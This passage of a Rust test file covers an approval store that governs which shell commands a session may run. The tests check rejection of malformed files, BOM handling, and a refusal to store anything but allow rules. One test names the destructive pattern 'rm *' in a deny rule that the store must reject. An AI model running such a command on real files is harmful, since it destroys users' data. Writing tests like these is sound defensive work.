            matches!(error, ApprovalError::NotUnderstood { .. }),
            "{name}: {error}"
        );
        assert!(error.to_string().contains(mentions), "{name}: {error}");
        assert!(
            error.to_string().contains("none of them applies"),
            "{name}: {error}"
        );
        // A session counts nothing of it.
        let engine = session(&scratch, &Opened::with(&person));
        assert_eq!(said(&shell(&engine, "make")), Ask, "{name}");
        // A change to it fails too, and leaves it as it was.
        let proposed = store.propose(
            ApprovalChange::Allow(vec![allow("make *")]),
            &person.verifier(),
        );
        assert!(proposed.is_err(), "{name}");
        assert!(
            store.withdraw(&[ApprovalId::new("ap_1")]).is_err(),
            "{name}"
        );
        assert_eq!(std::fs::read_to_string(&file).unwrap(), *contents, "{name}");
    }
    // A file with nothing wrong reads, with or without a byte-order mark.
    let scratch = cineris_testkit::scratch!("approvals_strict_ok");
    scratch.file(
        format!("approvals/{PROJECT}.toml"),
        "\u{feff}version = 1\r\n[[approval]]\r\nid = \"ap_7\"\r\ncreated_at = \"2026-11-13T10:00:00Z\"\r\n\
         rule = { effect = \"exec\", match = \"make *\", action = \"allow\" }\r\n",
    );
    let read = store(&scratch).read(None).unwrap();
    assert_eq!(ids(read.not_counting()), ["ap_7"]);
    // A missing file holds none.
    let missing = store(&cineris_testkit::scratch!("approvals_missing"))
        .read(Some(&person.verifier()))
        .unwrap();
    assert!(missing.counting().is_empty() && missing.not_counting().is_empty());
    assert_eq!(missing.checked(), Checked::Empty);
}

#[test]
fn the_store_refuses_to_store_anything_but_an_allow() {
    let scratch = cineris_testkit::scratch!("approvals_only_allow");
    let store = store(&scratch);
    let person = Person::new();
    let error = store
        .propose(
            ApprovalChange::Allow(vec![
                allow("make *"),
                rule(Effect::Exec, "rm *", RuleAction::Deny),
            ]),
            &person.verifier(),
        )
        .unwrap_err();
    assert!(error.to_string().contains("can only allow"), "{error}");
    assert!(!store.path().exists(), "nothing was written");
}
